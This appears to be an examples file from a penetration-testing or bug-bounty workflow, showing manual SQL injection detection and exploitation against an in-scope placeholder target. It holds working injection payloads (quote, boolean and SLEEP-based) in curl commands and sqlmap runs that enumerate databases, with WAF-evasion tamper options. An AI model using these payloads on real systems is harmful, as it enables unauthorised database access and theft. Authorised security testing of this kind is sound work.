# sqli — Examples

Target `app.target.com` in scope. Params from `outputs/enumeration/target.com/params-all.txt`.

## Example 1 — Manual detection on a search param

```bash
D=target.com
OUT=outputs/vulns/$D
B="https://app.$D/api/search"

curl -s -o /dev/null -w 'baseline: %{http_code} %{size_download}b %{time_total}s\n' "$B?q=test"
curl -s -o /dev/null -w 'quote:    %{http_code} %{size_download}b %{time_total}s\n' "$B?q=test'"
curl -s "$B?q=test'" | grep -iE 'sql|mysql|postgres|syntax|odbc' | head -3

# boolean pair
curl -s -o /dev/null -w 'true:  %{http_code} %{size_download}b\n' "$B?q=test' AND '1'='1"
curl -s -o /dev/null -w 'false: %{http_code} %{size_download}b\n' "$B?q=test' AND '1'='2"

# time-based
curl -s -o /dev/null -w 'sleep: %{http_code} %{time_total}s\n' "$B?q=test' AND SLEEP(5)-- -"
```

## Example 2 — sqlmap after confirmation

```bash
# save the request (Burp or curl --raw) to req.txt, then:
sqlmap -r req.txt --technique=BT --dbs --batch --threads=3 --level=2
# WAF blocking? add tamper:
sqlmap -r req.txt -p q --tamper=space2comment,between --technique=B --current-user --batch
```

## Example 3 — Lead entry

```json
{ "endpoint": "https://app.target.com/api/search?q=", "param": "q",
  "channel": "time", "dbms": "MySQL", "proof": "SLEEP(5) delayed 5.01s vs 0.12s baseline",
  "severity_hint": "high" }
```

Log to `sqli-leads.json` + `notes/session-<date>.md`.
